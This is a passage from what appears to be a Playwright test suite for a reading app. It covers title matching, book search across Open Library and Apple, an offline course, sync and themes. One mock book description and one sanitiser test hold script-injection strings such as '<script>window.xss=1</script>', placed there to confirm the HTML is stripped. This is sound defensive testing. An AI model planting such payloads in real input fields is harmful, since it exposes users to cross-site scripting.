        { key: '/works/OL2W', title: 'Dostoyevsky. Notes From Underground / White Nights / The Dream of a Ridiculous Man / Selections from The House of the Dead', author_name: ['Fyodor Dostoyevsky'], edition_count: 8 },
        { key: '/works/OL3W', title: 'Notes from the Underground and Other Stories', author_name: ['Fyodor Dostoevsky'], edition_count: 5 },
        { key: '/works/OL4W', title: "'Notes from the Underground' and 'the Gambler'", author_name: ['Fyodor Dostoevsky'], edition_count: 2 },
      ],
    },
    apDune: [
      { trackId: 597944491, trackName: 'Dune', artistName: 'Frank Herbert', releaseDate: '1975-09-01T07:00:00Z', artworkUrl100: 'https://is1-ssl.mzstatic.com/image/thumb/d/100x100bb.jpg', description: '<b><b>Frank Herbert’s classic masterpiece.</b></b><br /><br />Set on <i>Arrakis</i>.<script>window.xss=1</script>', genres: ['Science Fiction', 'Books'], averageUserRating: 4.5, userRatingCount: 8379 },
      { trackId: 1513813852, trackName: "Frank Herbert's Dune Saga Collection: Books 1 - 6", artistName: 'Frank Herbert', releaseDate: '2020-06-02T07:00:00Z', artworkUrl100: 'https://is1-ssl.mzstatic.com/image/thumb/e/100x100bb.jpg', description: '<b>Six novels</b>', genres: ['Science Fiction', 'Books'] },
    ],
    olDune: { numFound: 49549, docs: [{ key: '/works/OL893414W', title: 'Dune', author_name: ['Frank Herbert'], first_publish_year: 1965, number_of_pages_median: 604, ratings_average: 4.3, ratings_count: 477, subject: ['Science fiction'], first_sentence: ['A Beginning is the time for taking the most delicate care.'] }] },
    apHindi: [{ trackId: 1600362911, trackName: 'Godan', artistName: 'Premchand', releaseDate: '2021-11-22T08:00:00Z', description: 'Premchand’s most outstanding novel of Indian village society.', genres: ['Classics', 'Books'] }],
    olHindi: { numFound: 2, docs: [{ key: '/works/OL43311250W', title: 'प्रेमचंद कहानी', author_name: ['कमल केशोर गोयनका'], first_publish_year: 2010, subject: ['Short stories'] }] },
  };

  // 1. Pure unit tests on match.js & namer.js
  const M = await import('../assets/www/match.js');
  const N = await import('../assets/www/namer.js');
  const u = {
    notesEq: M.score({ title: 'Notes from Underground', author: 'Dostoevsky' }, { title: 'Notes from the Underground', author: 'Fyodor Dostoyevsky' }) > 0,
    authorFold: M.authorsAgree('Dostoevsky', 'Fyodor Dostoyevsky') === 'match' && M.authorsAgree('Dostoievski', 'Dostoevskii') === 'match' && M.authorsAgree('Tolstoy, Leo', 'L. Tolstoi') === 'match',
    authorList: M.authorsAgree('Fyodor Dostoevsky', 'Fyodor Dostoyevsky & Constance Garnett') === 'match',
    herbertConflict: M.authorsAgree('Frank Herbert', 'Brian Herbert') === 'conflict' && M.score({ title: 'Dune', author: 'Frank Herbert' }, { title: 'Dune', author: 'Brian Herbert' }) === 0,
    noCyrillic: M.score({ title: 'Notes from the Underground', author: 'Dostoevsky' }, { title: 'Записки изъ подполья', author: 'Фёдор Михайлович Достоевский' }) === 0,
    noSlashList: M.score({ title: 'Notes from the Underground', author: 'Dostoevsky' }, { title: 'Dostoyevsky. Notes From Underground / White Nights / The Dream of a Ridiculous Man / Selections from The House of the Dead', author: 'Fyodor Dostoyevsky' }) === 0,
    noOtherStories: M.score({ title: 'Notes from the Underground', author: 'Dostoevsky' }, { title: 'Notes from the Underground and Other Stories', author: 'Fyodor Dostoevsky' }) === 0,
    noBoxSet: M.score({ title: 'Dune', author: 'Frank Herbert' }, { title: "Frank Herbert's Dune Saga Collection: Books 1 - 6", author: 'Frank Herbert' }) === 0,
    noOmnibus: M.score({ title: 'Foundation', author: 'Isaac Asimov' }, { title: 'Foundation Omnibus 3-in-1', author: 'Isaac Asimov' }) === 0,
    noSummary: M.score({ title: 'Dune', author: 'Frank Herbert' }, { title: 'Dune: Summary and Study Guide', author: 'SparkNotes' }) === 0,
    volMismatch: M.score({ title: 'War and Peace', author: 'Leo Tolstoy' }, { title: 'War and Peace Volume 2', author: 'Leo Tolstoy' }) === 0,
    volMatch: M.score({ title: 'War and Peace, Part II', author: 'Tolstoy' }, { title: 'War and Peace Part 2', author: 'Leo Tolstoi' }) > 0,
    realCollOk: M.score({ title: 'Three Stories / Collected Tales', author: 'Alice Munro' }, { title: 'Three Stories / Collected Tales', author: 'Alice Munro' }) > 0,
    cleanestWins: M.best([
      { title: 'NOTES FROM THE UNDERGROUND (Enhanced Edition)', author: 'Fyodor Dostoyevsky', src: 'ol' },
      { title: 'Notes from the Underground', author: 'Fyodor Dostoevsky', src: 'ap' },
      { title: 'Notes from the Underground: A New Translation', author: 'Fyodor Dostoevsky & Constance Garnett', src: 'ol' },
    ], { title: 'Notes from Underground', author: 'Dostoevsky' })?.title === 'Notes from the Underground',
    htmlClean: M.cleanText('<b>Hello</b><br /><br />A&#xa0;B<script>x</script>') === 'Hello\n\nA B',
    coverSkipsToc: N.guessCoverPdf([[{ t: 'Table of Contents', size: 22, y: 10 }, { t: 'Chapter 1 .... 12', size: 12, y: 40 }]]) === null,
    coverSkipsMulti: N.guessCoverPdf([[
      { t: 'Notes from Underground', size: 28, y: 20 },
      { t: 'body', size: 10, y: 60 },
      { t: 'White Nights', size: 28, y: 160 },
      { t: 'body', size: 10, y: 200 },
      { t: 'The Gambler', size: 28, y: 300 },
    ]]) === null,
    sameRight: M.sameRightName('Notes from the Underground - Fyodor Dostoevsky', 'Notes from Underground', 'Dostoyevsky'),
    missingAuthNotSame: !M.sameRightName('Notes from the Underground', 'Notes from the Underground', 'Fyodor Dostoevsky'),
  };
  check('match.js & namer.js rules (exact bug, folding, refusals, volumes, collections, HTML, cover PDF)', Object.values(u).every(Boolean), JSON.stringify(u));

  // 2. Browser tests: exact rename bug, old cache ignored, already-right title, wrongly-renamed book recovered from file text
  const a = await device('M');
  // Seed poison into old ns-ol-cache and verify namer ignores it completely
  await a.evaluate(() => localStorage.setItem('ns-ol-cache', JSON.stringify({
    'https://openlibrary.org/search.json?title=Notes+from+the+Underground&author=Dostoevsky&fields=title,author_name,edition_count,cover_i&limit=12': { docs: [{ title: 'BAD OLD CACHE / Story 2 / Story 3', author_name: ['Dostoevsky'] }] },
  })));
  await a.route('**/_web*', async (r) => {
    const rawU = new URL(r.request().url()).searchParams.get('u') || '';
    const json = (o) => r.fulfill({ status: 200, headers: { 'Content-Type': 'application/octet-stream', 'X-Type': 'application/json' }, body: JSON.stringify(o) });
    if (/openlibrary\.org\/search\.json/.test(rawU) && /Notes/i.test(rawU)) return json(FX.olNotesBug);
    if (/itunes\.apple\.com\/search/.test(rawU) && /Notes/i.test(rawU)) return json({ results: FX.apNotes });
    return r.fulfill({ status: 404, headers: { 'X-Err': 'web' }, body: '' });
  });
  const rn = await a.evaluate(async () => {
    const N = await import('./namer.js');
    const makePdf = (text, meta = {}) => ({ epub: false, numPages: 1, getMetadata: async () => ({ info: meta }), getPage: async () => ({}) });
    const makeX = (text) => ({ raw: async () => ({ rows: [], text }) });
    const txt = '# Notes from the Underground\n\nBy Fyodor Dostoevsky.\n\nI am a sick man. I am a spiteful man.';
    // Already wrongly renamed book: must recover from file text, NOT book.title
    const wrongBook = { title: 'Dostoyevsky. Notes From Underground / White Nights / The Dream of a Ridiculous Man', drive: { title: 'scan01.pdf' } };
    const r1 = await N.findName(wrongBook, makePdf(txt), makeX(txt));
    // Already right title with clean filename: suggest nothing
    const rightBook = { title: 'Notes from the Underground - Fyodor Dostoevsky', drive: { title: 'Notes from the Underground - Fyodor Dostoevsky.pdf' } };
    const r2 = await N.findName(rightBook, makePdf(txt), makeX(txt));
    // Old cache key ignored
    const usedNewCache = !!localStorage.getItem('ns-name-cache-v2');
    return { r1, r2, usedNewCache };
  });
  check('rename bug fixed: refuses Cyrillic & slash-list, picks clean Apple title, ignores old ns-ol-cache, skips already-right', rn.r1?.label === 'Notes from the Underground - Fyodor Dostoevsky' && rn.r2 === null && rn.usedNewCache, JSON.stringify(rn));
  await a.unroute('**/_web*');

  // 3. Discover Book Search: parallel merge, slow second source, one down, both down, Show more, Hindi, spelling mistake, library link
  let mode = 'normal', seenUrls = [];
  await a.route('**/_web*', async (r) => {
    const rawU = new URL(r.request().url()).searchParams.get('u') || '';
    seenUrls.push(rawU);
    const json = (o, status = 200) => r.fulfill({ status, headers: { 'Content-Type': 'application/octet-stream', 'X-Type': 'application/json', ...(status >= 400 ? { 'X-Err': 'site' } : {}) }, body: JSON.stringify(o) });
    if (mode === 'both-down') return r.fulfill({ status: 500, headers: { 'X-Err': 'web' }, body: '' });
    if (/itunes\.apple\.com/.test(rawU)) {
      if (mode === 'ap-down') return json({}, 500);
      if (mode === 'typo' && !/browse/i.test(rawU)) return json({ results: [] });
      if (mode === 'typo') return json({ results: FX.apBrowser.slice(0, 1) });
      if (/dune/i.test(rawU)) return json({ results: FX.apDune });
      if (decodeURIComponent(rawU).includes('प्रेमचंद')) return json({ results: rawU.includes('country=us') ? FX.apHindi : [] });
      if (/browser/i.test(rawU)) return json({ results: FX.apBrowser });
      return json({ results: [] });
    }
    if (/openlibrary\.org\/search\.json/.test(rawU)) {
      if (mode === 'ol-down') return json({}, 500);
      if (mode === 'slow-ol') await new Promise((ok) => setTimeout(ok, 650));
      if (mode === 'typo') return json(decodeURIComponent(rawU).includes('~') ? { numFound: 1, docs: FX.olBrowser.docs.slice(1, 2) } : { numFound: 0, docs: [] });
      if (/dune/i.test(rawU)) return json(FX.olDune);
      if (decodeURIComponent(rawU).includes('प्रेमचंद')) return json(FX.olHindi);
      if (/browser/i.test(rawU)) return json(rawU.includes('offset=14') ? FX.olBrowserPage2 : FX.olBrowser);
      return json({ numFound: 0, docs: [] });
    }
    return r.fulfill({ status: 404, headers: { 'X-Err': 'web' }, body: '' });
  });

  // Seed 1 local book ("Dune - Frank Herbert") so we test both library search with match AND without match
  await a.evaluate(async () => {
    await __ns.S.save0('books', 'loc-dune', { title: 'Dune - Frank Herbert', pages: 400, size: 1000, added: Date.now(), opened: Date.now(), pct: 0, pos: { p: 1, o: 0 }, drive: { uri: 'drive:loc-dune', title: 'Dune.pdf', place: 'Google Drive', sha: 'd1', saved: Date.now() } }, true);
    __ns.discCtx().refreshLib();
  });
  await a.fill('#find', 'dune');
  check('library search with own match shows Search all books link', await a.locator('#grid button', { hasText: 'Search all books for “dune”' }).count() === 1);
  await a.fill('#find', 'browser');
  const libBtn = a.locator('#grid button', { hasText: 'Search all books for “browser”' });
  check('library search with no own match shows Search all books button', await libBtn.count() === 1);

  // Slow OL: Apple renders first, then OL merges WITHOUT moving first card node!
  mode = 'slow-ol'; seenUrls = [];
  await libBtn.click();
  await a.waitForFunction(() => document.querySelectorAll('#sheet .d-card').length >= 3, null, { timeout: 5000 });
  const early = await a.evaluate(() => {
    const first = document.querySelector('#sheet .d-card');
    first.dataset.keep = '1';
    return { n: document.querySelectorAll('#sheet .d-card').length, t0: first.querySelector('.d-title')?.textContent, status: document.querySelector('#sheet [role="status"]')?.textContent || '' };
  });
  await a.waitForFunction(() => document.querySelectorAll('#sheet .d-card').length >= 5, null, { timeout: 5000 });
  const after = await a.evaluate(() => ({
    sameNode: document.querySelector('#sheet .d-card')?.dataset.keep === '1',
    titles: [...document.querySelectorAll('#sheet .d-title')].map((x) => x.textContent),
    hpCount: [...document.querySelectorAll('#sheet .d-title')].filter((x) => x.textContent === 'High Performance Browser Networking').length,
    allHaveBlurb: [...document.querySelectorAll('#sheet .d-blurb')].every((x) => (x.textContent || '').trim().length > 5),
    noGb: true,
    hasMore: [...document.querySelectorAll('#sheet button')].some((x) => x.textContent === 'Show more'),
  }));
  check('slow second source: Apple shows first, OL merges without moving cards, no duplicates, all have blurb', early.n === 3 && after.sameNode && after.hpCount === 1 && after.allHaveBlurb && after.hasMore && !seenUrls.some((u) => u.includes('googleapis')), JSON.stringify({ early, after }));

  // Show more appends page 2 with no repeats
  mode = 'normal';
  await btn(a, 'Show more').click();
  await a.waitForFunction(() => document.querySelector('#sheet').innerText.includes('Web Browser Engineering'));
  const moreHp = await a.evaluate(() => [...document.querySelectorAll('#sheet .d-title')].filter((x) => x.textContent === 'High Performance Browser Networking').length);
  check('Show more loads next page with no repeats', moreHp === 1, String(moreHp));

  // Dune: Apple HTML stripped cleanly, no XSS, collection kept out only in namer (search shows clean text)
  await a.fill('[aria-label="Search books online"]', 'dune');
  await a.press('[aria-label="Search books online"]', 'Enter');
  await a.waitForFunction(() => document.querySelector('#sheet').innerText.includes('Arrakis'));
  const duneOk = await a.evaluate(() => ({ xss: !!window.xss, txt: document.querySelector('#sheet').innerText }));
  check('Enter searches and Apple HTML description is safe plain text', !duneOk.xss && !duneOk.txt.includes('<b>') && !duneOk.txt.includes('<br'), duneOk.txt.slice(0, 300));

  // One source down (OL down) -> Apple still shown
  mode = 'ol-down';
  await a.fill('[aria-label="Search books online"]', 'browser');
  await btn(a, 'Search').click();
  await a.waitForFunction(() => document.querySelectorAll('#sheet .d-card').length >= 2);
  check('one source down never hides the other', (await a.locator('#sheet').innerText()).includes('Building Browser Extensions'));

  // Both down -> "Could not reach" + "Try again" (NOT "Nothing found")
  mode = 'both-down';
  await a.fill('[aria-label="Search books online"]', 'browser');
  await btn(a, 'Search').click();
  await a.waitForFunction(() => /Could not reach/i.test(document.querySelector('#sheet').innerText));
  const bd = await a.locator('#sheet').innerText();
  check('both sources down shows Could not reach and Try again', !/Nothing found/i.test(bd) && bd.includes('Try again'), bd.slice(0, 260));

  // Hindi query queries both country=us and country=in
  mode = 'normal'; seenUrls = [];
  await a.fill('[aria-label="Search books online"]', 'प्रेमचंद');
  await btn(a, 'Search').click();
  await a.waitForFunction(() => document.querySelector('#sheet').innerText.includes('Godan') || document.querySelector('#sheet').innerText.includes('प्रेमचंद कहानी'));
  check('Hindi query checks both country=us and country=in', seenUrls.some((u) => u.includes('country=us')) && seenUrls.some((u) => u.includes('country=in')), JSON.stringify(seenUrls));

  // Spelling mistake retry shows "Showing results for …"
  mode = 'typo';
  await a.fill('[aria-label="Search books online"]', 'browsr netwrking');
  await btn(a, 'Search').click();
  await a.waitForFunction(() => /Showing results for/i.test(document.querySelector('#sheet').innerText));
  check('spelling mistake retries once and says Showing results for', /Showing results for/i.test(await a.locator('#sheet').innerText()));

  // Second search cancels first
  mode = 'slow-ol';
  await a.fill('[aria-label="Search books online"]', 'browser');
  await btn(a, 'Search').click();
  await a.waitForTimeout(80);
  mode = 'normal';
  await a.fill('[aria-label="Search books online"]', 'dune');
  await btn(a, 'Search').click();
  await a.waitForFunction(() => document.querySelector('#sheet').innerText.includes('Arrakis'));
  await a.waitForTimeout(750);
  const finalTxt = await a.locator('#sheet').innerText();
  check('second search cancels first cleanly', finalTxt.includes('Arrakis') && !finalTxt.includes('Browser Ecstasy') && !finalTxt.includes('Browser Hacker'), finalTxt.slice(0, 250));
},
async course() {
  const lum = (rgb) => { const m = rgb.match(/\d+/g).map(Number).map((v) => { v /= 255; return v <= .03928 ? v / 12.92 : ((v + .055) / 1.055) ** 2.4; }); return .2126 * m[0] + .7152 * m[1] + .0722 * m[2]; };
  const cr = (a, b) => { const l1 = lum(a), l2 = lum(b); return (Math.max(l1, l2) + .05) / (Math.min(l1, l2) + .05); };
  const noSide = (p) => p.evaluate(() => { const h = document.querySelector('#learn'), sc = h.shadowRoot.querySelector('.scroll'); return { doc: document.documentElement.scrollWidth <= window.innerWidth + 1, sc: sc.scrollWidth <= sc.clientWidth + 1, sw: sc.scrollWidth, cw: sc.clientWidth }; });
  const a = await device('A', { width: 390, height: 800 });
  const b = await device('B', { width: 390, height: 800 });
  await shot(a, 'course-lib-390');
  // 1. Opens offline with no external requests
  down = true;
  const ext = [];
  a.on('request', (r) => { if (!r.url().startsWith(HOME) && !/^(blob|data):/.test(r.url())) ext.push(r.url()); });
  await a.evaluate(() => { window.__origNow = Date.now; const base = new Date(2026, 11, 27, 10, 0).getTime(); Date.now = () => base; });
  await a.click('#libLearn');
  await a.waitForFunction(() => window.__learn?.ids().length === 280);
  check('course opens offline with 280 lessons', await a.evaluate(() => __learn.ids().length === 280 && !document.querySelector('#learn').hidden));
  check('no external requests when opening course offline', !ext.length, ext.join(', '));
  await a.waitForTimeout(250);
  await shot(a, 'course-home-390');
  const h390 = await noSide(a);
  check('course home 390x800 no sideways scroll', h390.doc && h390.sc, JSON.stringify(h390));

  // Search filters titles
  await a.evaluate(() => { const i = __learn.shadow().querySelector('.find'); i.value = 'profit and loss'; i.dispatchEvent(new Event('input')); });
  const hits = await a.evaluate(() => __learn.shadow().querySelectorAll('.parts .li').length);
  check('course search finds lessons', hits >= 1 && hits < 20, String(hits));
  await a.evaluate(() => { const i = __learn.shadow().querySelector('.find'); i.value = ''; i.dispatchEvent(new Event('input')); });

  // 2. Today rule: 05:59, 06:01, two days pause
  check('initial today is ac1', await a.evaluate(() => __learn.today()) === 'ac1');
  await a.evaluate(() => __learn.openLesson('ac1'));
  await a.waitForFunction(() => __learn.shadow().querySelector('.ln-tick'));
  await a.evaluate(() => __learn.shadow().querySelector('.ln-tick').click());
  await a.waitForFunction(() => 'ac1' in __learn.state().done);
  check('ticking ac1 keeps today as ac1 before next morning', await a.evaluate(() => __learn.today()) === 'ac1');
  await a.evaluate(() => { Date.now = () => new Date(2026, 11, 28, 5, 59).getTime(); });
  check('at 05:59 next day today is still ac1', await a.evaluate(() => __learn.today()) === 'ac1');
  await a.evaluate(() => { Date.now = () => new Date(2026, 11, 28, 6, 1).getTime(); });
  check('at 06:01 next day today advances to ac2', await a.evaluate(() => __learn.today()) === 'ac2');
  await a.evaluate(() => { Date.now = () => new Date(2026, 11, 30, 10, 0).getTime(); });
  check('after two days pause today advances to ac4', await a.evaluate(() => __learn.today()) === 'ac4');
  await a.evaluate(() => { Date.now = window.__origNow; });

  // Back order: lesson -> course -> library
  check('Back from lesson goes to course home', await a.evaluate(() => __back() && !document.querySelector('#learn').hidden && !!__learn.shadow().querySelector('.hero')));
  check('Back from course home goes to library', await a.evaluate(() => __back() && document.querySelector('#learn').hidden));
  check('Back from library returns false', await a.evaluate(() => !__back()));

  // 3. Sync ticks, unticks, concurrent ticks, and older app version in between
  down = false;
  await sync(a); await sync(b);
  await b.click('#libLearn');
  await b.waitForFunction(() => window.__learn?.ids().length === 280);
  check('tick on A shows on B', await b.evaluate(() => 'ac1' in __learn.state().done));
  // Untick ac1 on B
  await b.evaluate(() => __learn.openLesson('ac1'));
  await b.waitForFunction(() => __learn.shadow().querySelector('.ln-tick')?.getAttribute('aria-pressed') === 'true');
  await b.evaluate(() => __learn.shadow().querySelector('.ln-tick').click());
  await b.waitForFunction(() => !('ac1' in __learn.state().done));
  await sync(b); await sync(a);
  check('untick on B removes tick on A', await a.evaluate(() => !('ac1' in __learn.state().done)));
  // Concurrent ticks on different lessons
  await a.evaluate(async () => { await __learn.open({ S: __ns.S, File: __ns.File, Cloud: __ns.Cloud, syncSoon: () => {}, aaSheet: () => {}, copy: () => {}, getDisplay: () => ({}) }); await __learn.openLesson('ac3'); });
  await a.waitForFunction(() => __learn.shadow().querySelector('.ln-tick'));
  await a.evaluate(() => __learn.shadow().querySelector('.ln-tick').click());
  await a.waitForFunction(() => 'ac3' in __learn.state().done);
  await b.evaluate(() => __learn.openLesson('ac5'));
  await b.waitForFunction(() => __learn.shadow().querySelector('.ln-tick'));
  await b.evaluate(() => __learn.shadow().querySelector('.ln-tick').click());
  await b.waitForFunction(() => 'ac5' in __learn.state().done);
  await sync(a); await sync(b); await sync(a);
  const bothA = await a.evaluate(() => Object.keys(__learn.state().done).sort().join(','));
  const bothB = await b.evaluate(() => Object.keys(__learn.state().done).sort().join(','));
  check('concurrent ticks on A and B are both kept', bothA === 'ac3,ac5' && bothB === 'ac3,ac5', `${bothA} vs ${bothB}`);
  // Older app version rewrites library.json without "learn"
  const lf = [...D.values()].find((f) => f.name === 'library.json');
  const oldBody = JSON.parse(lf.body.toString()); delete oldBody.learn; lf.body = Buffer.from(JSON.stringify(oldBody)); lf.mod = clock += 1000;
  await sync(a);
  check('older app version syncing in between does not wipe learn', await a.evaluate(() => Object.keys(__learn.state().done).sort().join(',')) === 'ac3,ac5' && !!lib().learn?.done?.ac3 && !!lib().learn?.done?.ac5);

  // Sync settles with no extra writes
  const writes = () => log.filter((l) => /^(PATCH|PUT|POST)/.test(l)).length;
  await sync(a); await sync(b); const w0 = writes(); await sync(a); await sync(b);
  check('course sync settles without extra writes', writes() === w0, `${writes() - w0}`);

  // 4. Open ac8 (formula, table, interactive chart) — screenshot, slider, selection menu, themes
  await a.evaluate(() => __learn.openLesson('ac8'));
  await a.waitForFunction(() => __learn.shadow().querySelector('article[data-id="ac8"] .ln-f'));
  await a.evaluate(() => __learn.mountChartsNow());
  await a.waitForTimeout(250);
  await shot(a, 'course-lesson-390');
  await a.evaluate(() => { const c = __learn.shadow().querySelector('ln-chart'); c?.scrollIntoView({ block: 'center' }); });
  await a.waitForTimeout(150);
  await shot(a, 'course-chart-390');
  const l390 = await noSide(a);
  check('lesson 390x800 no sideways scroll', l390.doc && l390.sc, JSON.stringify(l390));

  // Slider moves chart and its sentence
  const moved = await a.evaluate(async () => {
    const c = __learn.shadow().querySelector('ln-chart'), r = c.shadowRoot.querySelector('input[type=range]');
    const s0 = c.shadowRoot.querySelector('.say').textContent, g0 = c.shadowRoot.querySelector('svg').innerHTML;
    r.value = String(Math.min(+r.max, +r.value + (+r.step || 1) * 5));
    r.dispatchEvent(new Event('input', { bubbles: true }));
    await new Promise((k) => requestAnimationFrame(() => requestAnimationFrame(k)));
    return { sayChanged: c.shadowRoot.querySelector('.say').textContent !== s0, svgChanged: c.shadowRoot.querySelector('svg').innerHTML !== g0 };
  });
  check('slider moves chart and its sentence', moved.sayChanged && moved.svgChanged, JSON.stringify(moved));

  // Selection menu: Explain hidden without window.__explain, shown when present
  const selCheck = async () => a.evaluate(async () => {
    const sr = __learn.shadow(), p = sr.querySelector('article p'), t = document.createTreeWalker(p, 4).nextNode();
    const r = document.createRange(); r.setStart(t, 0); r.setEnd(t, Math.min(12, t.data.length));
    const sel = sr.getSelection ? sr.getSelection() : document.getSelection();
    sel.removeAllRanges(); sel.addRange(r);
    document.dispatchEvent(new Event('selectionchange'));
    await new Promise((k) => setTimeout(k, 50));
    const bar = sr.querySelector('.sel-bar'), ex = bar.querySelector('button'), cp = bar.querySelectorAll('button')[1];
    return { open: !bar.hidden, explainHidden: ex.hidden, copyShown: !cp.hidden };
  });
  await a.evaluate(() => { getSelection().removeAllRanges(); const p = document.querySelector('#learn article p:not([class])'); p.scrollIntoView({ block: 'center' }); }); await a.waitForTimeout(200);
  await a.evaluate(() => { const p = document.querySelector('#learn article p:not([class])'), r = document.createRange(), n = document.createTreeWalker(p, 4).nextNode(); r.setStart(n, 7); r.setEnd(n, 9); const b = r.getBoundingClientRect(); p.dispatchEvent(new PointerEvent('pointerdown', { bubbles: true, composed: true, isPrimary: true, pointerType: 'touch', clientX: b.left + 2, clientY: b.top + b.height / 2 })); });
  await a.waitForTimeout(800); check('press and hold picks a word and offers Explain', await a.evaluate(() => /^\S+\s*$/.test(String(getSelection())) && !__learn.shadow().querySelector('.sel-bar').hidden), await a.evaluate(() => String(getSelection())));
  const s1 = await selCheck();
  check('Explain and Copy are offered in a lesson', s1.open && !s1.explainHidden && s1.copyShown, JSON.stringify(s1));
  await a.evaluate(() => { localStorage.setItem('ns-ai-sess', JSON.stringify({ s: 'lesson-sess', at: Date.now() })); localStorage.setItem('ns-ai-ok', '1'); const f = window.fetch; window.__f = f; window.fetch = async (u, o) => { if (!String(u).includes('/api/explain')) return f(u, o); window.__lessonAsk = JSON.parse(o.body); return new Response('data: {"t":"## Main idea\\n\\nMoney **earned**."}\n\ndata: {"done":true,"left":9}\n\n', { headers: { 'content-type': 'text/event-stream' } }); }; });
  await a.evaluate(() => __learn.shadow().querySelector('.sel-bar button').click());
  await a.waitForSelector('#sheet .ai-ans strong');
  const la = await a.evaluate(() => ({ b: window.__lessonAsk, save: [...document.querySelectorAll('#sheet button')].some((x) => /Save/.test(x.textContent)) }));
  check('Gemini gets the lesson as the book', la.b.title.includes('profit and loss') && la.b.chapter === 'Accounting, very slowly' && la.b.about.includes('course') && la.b.after.length > 0 && !la.save, JSON.stringify(la).slice(0, 600));
  await shot(a, 'course-explain-390');
  await a.evaluate(() => { window.fetch = window.__f; __back(); });
  check('closing Explain stays in the lesson', await a.evaluate(() => __learnActive()));
  await a.evaluate(() => { window.__explained = null; window.__explain = (text, meta) => { window.__explained = { text, meta }; }; });
  const s2 = await selCheck();
  check('Explain shown when window.__explain exists', s2.open && !s2.explainHidden, JSON.stringify(s2));
  await a.evaluate(() => __learn.shadow().querySelector('.sel-bar button').click());
  const ex = await a.evaluate(() => window.__explained);
  check('Explain passes lesson metadata and context', !!ex?.text && ex.meta?.title?.includes('profit and loss') && ex.meta?.chapter === 'Accounting, very slowly' && typeof ex.meta?.before === 'string' && typeof ex.meta?.after === 'string', JSON.stringify(ex));

  // Dark and e-ink colours readable
  const themeCheck = async (paper) => a.evaluate(async (p) => {
    localStorage.setItem('ns-display', JSON.stringify({ ...JSON.parse(localStorage.getItem('ns-display') || '{}'), paper: p }));
    document.documentElement.setAttribute('style', document.documentElement.getAttribute('style') + ' ');
    await new Promise((k) => setTimeout(k, 30));
    const h = document.querySelector('#learn'), sr = __learn.shadow(), c = sr.querySelector('ln-chart'), art = sr.querySelector('article');
    return {
      paper: h.dataset.paper,
      bg: getComputedStyle(sr.querySelector('.shell')).backgroundColor,
      ink: getComputedStyle(art).color,
      mute: getComputedStyle(sr.querySelector('.ln-meta')).color,
      dk: c?.hasAttribute('dk'),
      cBg: getComputedStyle(c.shadowRoot.querySelector('.say')).color,
      ca: getComputedStyle(c).getPropertyValue('--ca').trim(),
    };
  }, paper);
  const dk = await themeCheck('night');
  await a.waitForTimeout(200);
  await shot(a, 'course-chart-dark-390');
  check('dark theme readable and charts switch to dk', dk.paper === 'night' && dk.dk && cr(dk.ink, dk.bg) >= 7 && cr(dk.mute, dk.bg) >= 4.5, JSON.stringify(dk));
  const ik = await themeCheck('ink');
  await a.waitForTimeout(200);
  await shot(a, 'course-chart-ink-390');
  check('e-ink theme readable', ik.paper === 'ink' && !ik.dk && cr(ik.ink, ik.bg) >= 15 && cr(ik.mute, ik.bg) >= 7, JSON.stringify(ik));
  await themeCheck('paper');

  // Payoff picture lesson screenshot
  const picTest = await a.evaluate(async () => {
    for (const id of __learn.ids()) {
      await __learn.openLesson(id);
      for (let i = 0; i < 40 && !__learn.shadow().querySelector(`article[data-id="${id}"] h1`); i++) await new Promise((k) => setTimeout(k, 10));
      const pic = __learn.shadow().querySelector('.ln-pic');
      if (pic) {
        const r = pic.querySelector('input'), o = pic.querySelector('output'), before = o.textContent;
        r.value = r.max; r.dispatchEvent(new Event('input', { bubbles: true }));
        pic.scrollIntoView({ block: 'center' });
        return { id, changed: o.textContent !== before, hasSvg: pic.querySelectorAll('svg path').length >= 2 };
      }
    }
    return null;
  });
  check('payoff picture slider updates sentence', !!picTest?.changed && picTest.hasSvg, JSON.stringify(picTest));
  await a.waitForTimeout(250);
  await shot(a, 'course-pic-390');

  // 5. ALL 280 lessons render with no error and no empty chart
  const scanAll = await a.evaluate(async () => {
    const ids = __learn.ids(), bad = []; let charts = 0, pics = 0;
    for (const id of ids) {
      await __learn.openLesson(id);
      for (let i = 0; i < 40 && !__learn.shadow().querySelector(`article[data-id="${id}"] h1`); i++) await new Promise((k) => setTimeout(k, 10));
      const art = __learn.shadow().querySelector(`article[data-id="${id}"]`);
      if (!art || !art.querySelector('h1')?.textContent.trim()) { bad.push(id + ':empty'); continue; }
      await __learn.mountChartsNow();
      const cs = [...art.querySelectorAll('ln-chart')];
      charts += cs.length;
      for (const c of cs) {
        const svg = c.shadowRoot?.querySelector('svg');
        if (!svg || !svg.querySelector('path,rect,line,circle,text')) bad.push(`${id}:${c.getAttribute('k')}:empty-chart`);
      }
      const ps = [...art.querySelectorAll('.ln-pic')];
      pics += ps.length;
      for (const p of ps) if (!p.querySelector('svg path')) bad.push(`${id}:empty-pic`);
    }
    return { count: ids.length, charts, pics, bad };
  });
  check('all 280 lessons render with non-empty charts and payoff pictures', scanAll.count === 280 && scanAll.charts === 440 && scanAll.pics === 15 && !scanAll.bad.length, JSON.stringify(scanAll).slice(0, 500));

  // Reading minutes recorded for 'course' with k:'c' without breaking statsSheet
  await a.evaluate(() => { __ns.Cloud.addPages('course', 5, '2026-12-27'); __ns.Cloud.noteRead('course', (e) => { e.m += 5; e.t = 'Course'; e.k = 'c'; }); });
  await a.evaluate(() => { __ns.statsSheet(); }); await a.waitForSelector('#sheet .st-line'); await a.evaluate(() => __back()); check('a closed sheet leaves the library out of reach behind a lesson', await a.evaluate(() => window.__learnActive() && document.querySelector('#lib').inert));
  await a.evaluate(() => __back()); // course home
  await a.evaluate(() => { __ns.statsSheet(); }); await a.waitForSelector('#sheet .st-line'); await a.evaluate(() => __back()); check('nor behind the course list', await a.evaluate(() => document.querySelector('#lib').inert));
  { const n = await a.evaluate(() => Object.keys(__learn.state().done).length); await a.evaluate(() => { __ns.statsSheet(); }); await stOpen(a, 'course'); const t = await a.locator('#sheet [data-k=course]').innerText(); check('the stats count the finance course: lessons and time', t.includes(`${n} of 280 lessons`) || (!n && /spent on it/.test(t)), n + ' ' + t); await shot(a, 'stats-course'); await a.evaluate(() => __back()); }
  await a.evaluate(() => __back()); // library
  check('and it is back in reach after the course', await a.evaluate(() => !document.querySelector('#lib').inert));
  await a.click('#libStats');
  await stOpen(a, 'all');
  const stTxt = await a.locator('#sheet').innerText();
  check('statsSheet works cleanly with course reading minutes', stTxt.includes('Your reading') && !stTxt.includes('undefined'));
  await a.evaluate(() => __back());

  // The big card: today's lesson until it is done, then the next one not done, at the end a friendly word
  { const g = await device('G', { width: 502, height: 837 });
